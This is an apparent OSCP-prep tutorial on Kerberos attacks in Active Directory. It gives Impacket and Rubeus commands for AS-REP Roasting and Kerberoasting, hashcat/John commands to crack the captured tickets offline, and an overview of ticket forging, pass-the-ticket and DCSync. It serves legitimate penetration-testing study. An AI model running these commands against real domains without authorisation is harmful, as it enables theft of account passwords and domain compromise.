# Kerberos in Active Directory

## When to open this guide

Open this page **after general enumeration has identified Kerberos or an Active Directory Domain Controller**. Port discovery and first-time domain discovery belong in [01 - Discovery and Enumeration](./01-Discovery-and-Enumeration.md), not here.

Before using the commands in this page, record:

| Value | What it means | Where to obtain it |
|---|---|---|
| `__DC_IP__` | Domain Controller IP address | Nmap/service enumeration, DNS SRV result or LDAP server details |
| `__DOMAIN_FQDN__` | DNS domain name, for example `corp.example.local` | LDAP RootDSE, DNS records or another confirmed domain clue |
| `__USERNAME__` | Known domain account name | SMB/RPC/LDAP enumeration, files, application config or lab evidence |
| `__PASSWORD__` | Password for the account | Credential discovery or authorised password audit |
| `__USER_LIST_FILE__` | Text file with one candidate username per line | User enumeration results |

**Do not guess `__DOMAIN_FQDN__`.** If the domain is unknown, return to [01 - Discovery and Enumeration: identify the domain when it is unknown](./01-Discovery-and-Enumeration.md#1a-identify-the-domain-when-the-fqdn-is-unknown). A NetBIOS name such as `CORP` is not automatically the DNS domain FQDN.

## 1. The Kerberos terms you need

Kerberos is ticket-based authentication. A Domain Controller normally runs the Key Distribution Center (KDC).

| Term | Meaning in plain English |
|---|---|
| KDC | Kerberos component on the Domain Controller that issues tickets |
| AS | Authentication Service. The part of the KDC involved in the initial ticket exchange |
| TGT | Ticket-Granting Ticket. A ticket used to ask for tickets to services |
| TGS | Ticket-Granting Service / service-ticket exchange. A TGS ticket is for a particular service |
| SPN | Service Principal Name. Identifies a service instance and is registered on the account used by that service |
| Pre-authentication | The normal preliminary proof that a user knows their Kerberos key before the KDC issues an AS response |
| Service account | An AD user or managed account under which a service runs |

### A simplified ticket flow

~~~text
Client                         Domain Controller (KDC)
  |                                      |
  |---- AS-REQ ------------------------->|  Initial ticket request
  |<--- AS-REP containing TGT -----------|  TGT issued
  |                                      |
  |---- TGS-REQ for an SPN ------------>|  Ask for a service ticket
  |<--- TGS-REP containing TGS ----------|  Service ticket issued
  |                                      |
  |---- Present TGS to service -------->|  Authenticate to that service
~~~

AS-REP Roasting targets a weakness in the initial AS exchange. Kerberoasting targets the service-ticket exchange. These are different conditions and different pieces of ticket material.

## 2. Choose the technique from the evidence

Do not run every Kerberos tool just because port 88 is open. First ask what you have discovered.

| What you know | What to investigate | Why |
|---|---|---|
| A valid username, but no password | AS-REP Roasting check | The account may not require Kerberos pre-authentication |
| Several valid usernames, but no password | AS-REP Roasting check against the known list | One or more accounts may have pre-authentication disabled |
| A valid domain username and password | Enumerate SPN-bearing accounts | Authenticated users can normally request service tickets for SPNs |
| An SPN-bearing account is found | Kerberoasting assessment | Its service ticket may be suitable for offline password auditing |
| You have a service-account key/hash and the required service details | Understand Silver Ticket conditions | A service ticket can be forged with the service account's key |
| You have the KRBTGT account secret and domain details | Understand Golden Ticket conditions | A TGT can be forged with the domain's KRBTGT key |
| You have a Kerberos ticket or an NT hash/AES key | Pass-the-Ticket or Overpass-the-Hash assessment | Reuse a ticket or obtain a TGT using key material |
| You find delegation attributes or a delegation-enabled account | Delegation assessment | The domain may have an unsafe delegation configuration |

**Important:** AS-REP Roasting and Kerberoasting are not mutually exclusive. A domain can contain accounts that meet both conditions. The account conditions, not the open port alone, decide which check is relevant.

## 3. AS-REP Roasting: account does not require pre-authentication

### What makes an account interesting?

Normally, a Kerberos client must perform pre-authentication before the KDC returns the normal AS response. An AD account can be configured with **Do not require Kerberos preauthentication**.

If you know the username of such an account, the KDC may return AS-REP material that can be saved and audited offline. The objective is to test whether the account's password can be recovered. This is not a request for a service ticket.

### Case A: you know only one username

Use this when earlier enumeration found one candidate account.

~~~bash
# Request AS-REP material for one known account without supplying its password.
impacket-GetNPUsers '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__ -no-pass -request -format hashcat -outputfile asrep.txt
~~~

Alternative name used by some Kali/package versions:

~~~bash
# Same Impacket script, using its Python script name.
GetNPUsers.py '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__ -no-pass -request -format hashcat -outputfile asrep.txt
~~~

### Case B: you have a list of usernames

Use this when SMB, RPC, LDAP, a file or another authorised source provided several candidate domain usernames.

~~~bash
# Test the supplied username list for accounts that do not require pre-authentication.
impacket-GetNPUsers '__DOMAIN_FQDN__/' -usersfile __USER_LIST_FILE__ -dc-ip __DC_IP__ -no-pass -request -format hashcat -outputfile asrep.txt
~~~

### Windows alternative: Rubeus

When you have an authorised Windows foothold and Rubeus is available:

~~~powershell
# Request AS-REP roastable material for one known domain account.
.\Rubeus.exe asreproast /user:__USERNAME__ /domain:__DOMAIN_FQDN__ /dc:__DC_HOST__ /format:hashcat
~~~

**CMD.exe alternative**

~~~cmd
REM Run from the directory containing Rubeus.exe.
Rubeus.exe asreproast /user:__USERNAME__ /domain:__DOMAIN_FQDN__ /dc:__DC_HOST__ /format:hashcat
~~~

| Part | Meaning |
|---|---|
| `asreproast` | Rubeus action for checking/requesting AS-REP material |
| `/user` | Selects one candidate domain account |
| `/domain` | Supplies the DNS domain name |
| `/dc` | Supplies the Domain Controller hostname |
| `/format:hashcat` | Requests Hashcat-style output where supported by the build |

Rubeus options can vary by build. Check `Rubeus.exe asreproast` help for the installed version. The Linux Impacket commands above are often more convenient from Kali.

### Understand the important Impacket options

| Part | Type | Meaning |
|---|---|---|
| `impacket-GetNPUsers` / `GetNPUsers.py` | Tool | Checks users for the no-pre-authentication account condition and can request AS-REP material |
| `'__DOMAIN_FQDN__/__USERNAME__'` | Target argument | Domain and one candidate username. Replace both placeholders |
| `'__DOMAIN_FQDN__/'` | Target argument | Domain with no username; use this form with `-usersfile` |
| `-usersfile` | Flag | Reads candidate usernames from the supplied file |
| `-dc-ip` | Flag | Gives the Domain Controller IP address |
| `-no-pass` | Flag | Do not ask for or send a password for the candidate account |
| `-request` | Flag | Request the TGT/AS-REP material rather than only checking account information |
| `-format hashcat` | Options | Format the returned material for Hashcat |
| `-outputfile` | Flag | Write the output to a file |

**How to interpret the result**

- If AS-REP material is returned, save it and identify its encryption type before choosing a cracking format.
- If the account reports that pre-authentication is required, this account is not an AS-REP roast target through this condition.
- If the username is invalid, misspelled or from another domain, the check cannot provide useful material.
- No result for one username does not prove that no other account is configured this way.

### Offline password auditing

For the common RC4/etype 23 Hashcat AS-REP format:

~~~bash
# Audit the saved etype 23 AS-REP material against a wordlist locally.
hashcat -m 18200 asrep.txt __WORDLIST__
~~~

John the Ripper alternative:

~~~bash
# Audit AS-REP material with John the Ripper.
john --format=krb5asrep --wordlist=__WORDLIST__ asrep.txt
~~~

The Hashcat mode above is for the common `$krb5asrep$23$` format. Do not force mode 18200 on a different encryption type. Check the returned hash prefix and the installed Hashcat/John format support first. Offline cracking does not send password guesses to the Domain Controller.

## 4. SPN enumeration and Kerberoasting

### What does an SPN tell you?

A Service Principal Name identifies a service instance and is registered on the AD account that the service uses.

Example:

~~~text
MSSQLSvc/sql01.corp.local:1433
~~~

This identifies an MSSQL service instance on `sql01.corp.local` listening on port `1433`.

If an enumeration result looks like this:

~~~text
ServicePrincipalName                Name
------------------------------------------------
MSSQLSvc/sql01.corp.local:1433      svc_sql
HTTP/web01.corp.local               svc_web
~~~

It means:

- `svc_sql` is the AD account associated with the SQL SPN shown.
- `svc_web` is the AD account associated with the HTTP SPN shown.

It does **not** prove that either account can log in to the service, nor does it prove that its password is weak. SPN registration is a lead for further assessment.

### Why Kerberoasting is possible

A normal authenticated domain user can generally request a service ticket for an SPN. The ticket contains encrypted material protected using the associated service account's key. The requester does not need to know the service account's password just to request the ticket.

The returned TGS material can be assessed offline. A successful crack may reveal the service account password.

### Case A: you have one valid domain credential and want to enumerate SPNs

You do not need a list of service-account usernames. The tool queries Active Directory for accounts with SPNs.

~~~bash
# Enumerate SPN-bearing accounts using one valid domain account.
impacket-GetUserSPNs '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__
~~~

The password is normally requested interactively if it is not supplied in the target argument. This keeps it out of the command text.

### Case B: request service-ticket material for all discovered SPN accounts

Only request ticket material when the assessment scope and objective call for it.

~~~bash
# Request TGS material for SPN-bearing accounts and save the output.
impacket-GetUserSPNs '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__ -request -outputfile tgs.txt
~~~

### Case C: request material for one specific SPN account

If enumeration returned a single account such as `svc_sql`, use `-request-user` to target it. The account in the target argument is still the valid account you use to authenticate; `-request-user` is the SPN account you want the ticket for.

~~~bash
# Request a service ticket for one specific SPN-bearing account.
impacket-GetUserSPNs '__DOMAIN_FQDN__/__USERNAME__' -dc-ip __DC_IP__ -request-user __SPN_ACCOUNT__ -outputfile one-tgs.txt
~~~

### Alternative tool: Rubeus on Windows

~~~powershell
# Enumerate/request Kerberoast material for one SPN-bearing account.
.\Rubeus.exe kerberoast /user:__SPN_ACCOUNT__ /nowrap
~~~

**CMD.exe alternative**

~~~cmd
REM Run from the directory containing Rubeus.exe.
Rubeus.exe kerberoast /user:__SPN_ACCOUNT__ /nowrap
~~~

| Part | Meaning |
|---|---|
| `kerberoast` | Rubeus action for finding/requesting service-ticket material |
| `/user` | Selects one SPN-bearing account to target |
| `/nowrap` | Keeps long ticket output on one line |

Rubeus can also request material for accounts it discovers, depending on the build and options. Check its help and output options. Do not assume every Rubeus build produces identical output.

### Understand the important GetUserSPNs options

| Part | Type | Meaning |
|---|---|---|
| `impacket-GetUserSPNs` / `GetUserSPNs.py` | Tool | Queries AD for user accounts with SPNs and can request service tickets |
| `'__DOMAIN_FQDN__/__USERNAME__'` | Target argument | The valid domain account used to authenticate |
| `-dc-ip` | Flag | IP address of the Domain Controller |
| `-request` | Flag | Request TGS material for discovered SPN accounts |
| `-request-user` | Flag | Request material for one named SPN-bearing account |
| `-outputfile` | Flag | Save returned material to a file |

### Offline password auditing

For the common RC4/etype 23 Kerberoast format:

~~~bash
# Audit etype 23 TGS material with Hashcat mode 13100.
hashcat -m 13100 tgs.txt __WORDLIST__
~~~

John the Ripper alternative:

~~~bash
# Audit Kerberos TGS material with John the Ripper.
john --format=krb5tgs --wordlist=__WORDLIST__ tgs.txt
~~~

The Hashcat example is for `$krb5tgs$23$`. AES ticket material uses different formats/modes. Check the hash prefix and current tool support before selecting a mode. A ticket that cannot be cracked with the chosen wordlist is not proof that the account is safe or unsafe; it may simply use a strong password or a different format.

## 5. What to do after a password is recovered

A cracked password is a credential, not proof of administrator access.

1. Record which account the password belongs to.
2. Validate it first against the service or file context where it was discovered.
3. Confirm whether it is a domain account or a local account. Do not assume a GPP password, application password or service password is necessarily a domain user's password.
4. Test only the services that your earlier scan showed as open and that are in scope.
5. If it authenticates, record the account's privileges and continue with LDAP, SMB, WinRM or other relevant enumeration.
6. If it fails, check the domain/account format, target host, password expiry or whether the credential was changed. Do not respond by spraying it blindly across the domain.

Use [AD Decision Guide](./AD-Decision-Guide.md) for the service-by-service credential validation path.

## 6. Other Kerberos-related techniques in PEN-200 / OSCP preparation

AS-REP Roasting and Kerberoasting are the two main **roasting** techniques, but they are not the only Kerberos-related topics in the current PEN-200 learning plan.

| Topic | What it means | What must already be available | Study priority |
|---|---|---|---|
| AS-REP Roasting | Obtain AS-REP material from an account that does not require pre-authentication, then audit it offline | A valid candidate username and the account setting | Core |
| Kerberoasting | Request a TGS for an SPN and audit the ticket material offline | Valid domain credentials and an SPN-bearing account | Core |
| Silver Ticket | Forge a service ticket for a particular service | Relevant service account key/hash, SPN and domain details | Core syllabus topic; advanced prerequisites |
| Golden Ticket | Forge a TGT using the KRBTGT account secret | KRBTGT key/hash and domain details | Core syllabus topic; high-privilege prerequisite |
| Pass-the-Ticket | Reuse an obtained Kerberos ticket for authentication | A usable ticket and a service/host where it is accepted | Core lateral-movement topic |
| Overpass-the-Hash / Pass-the-Key | Use an NT hash or Kerberos key to obtain Kerberos ticket material | Suitable account key material and domain/DC context | Core lateral-movement topic |
| Delegation abuse | Investigate unconstrained, constrained or resource-based constrained delegation configurations | Relevant delegation attributes/permissions and a usable identity or host context | Useful additional AD topic; learn after the core flow |
| DCSync | Abuse directory replication rights to request password data from a DC | Replication rights such as the required directory replication permissions | Core PEN-200 topic, but **not a Kerberos ticket attack** |

OffSec's current PEN-200 learning plan explicitly lists AS-REP Roasting, Kerberoasting, Silver Tickets and Domain Controller Synchronization in its AD authentication week. The following week covers Pass-the-Ticket, Overpass-the-Hash and Golden Ticket. The current OSCP+ Body of Knowledge also lists SPN abuse, forged service tickets and impersonating a Domain Controller to retrieve credentials. This is a syllabus map, **not a promise that every technique appears on an exam target**.

### Keep the attack families separate

- **Roasting**: request ticket material and try to recover the account secret offline.
- **Ticket passing**: use an existing ticket.
- **Ticket forging**: create a ticket using a suitable account secret.
- **Delegation abuse**: exploit how one service is trusted to act on behalf of users.
- **DCSync**: use directory replication permissions to retrieve credential data; it is not Kerberoasting.

Do not jump to Silver/Golden Tickets or DCSync just because Kerberos is open. They require specific high-value secrets or permissions. First build the domain picture, obtain and validate credentials, and follow evidence.

## 7. Troubleshooting checklist

| Symptom | Checks |
|---|---|
| Unknown domain / realm error | Confirm the DNS FQDN. Do not substitute a NetBIOS name without verifying the tool's expected format |
| Cannot find the KDC | Confirm DC IP, DNS resolution and Kerberos reachability |
| Username not found | Check spelling, domain, account source and whether it is a local rather than domain account |
| Pre-authentication required | This account is not AS-REP roastable through the no-pre-authentication condition |
| No SPN accounts returned | Check whether credentials work, LDAP is reachable and the account has permission to enumerate; no result is not a reason to invent SPNs |
| SPN found but no ticket/hash output | Check tool version, request options, account state and tool errors |
| Ticket returned but cracking tool rejects it | Inspect the exact prefix/encryption type and choose a compatible format/mode |
| Authentication works on one service but not another | Credentials are not universal; check service-specific authentication and authorization |

Kerberos also depends on correct time. Excessive clock skew between the client and domain environment can cause ticket validation errors.

## References

- [OffSec PEN-200 Learning Plan](https://help.offsec.com/hc/en-us/articles/15541765522196-OffSec-PEN-200-Learning-Plan-12-Week)
- [OffSec OSCP+ Body of Knowledge](https://help.offsec.com/hc/en-us/articles/38543335188756-OSCP-Body-of-knowledge)
- [Microsoft - Kerberos authentication overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview)
- [Microsoft - Kerberos delegation overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [Impacket](https://github.com/fortra/impacket)
- [Impacket GetNPUsers source](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)
- [Impacket GetUserSPNs source](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py)
- [Rubeus roasting documentation](https://specterops.gitbook.io/ghostpack/rubeus/roasting)
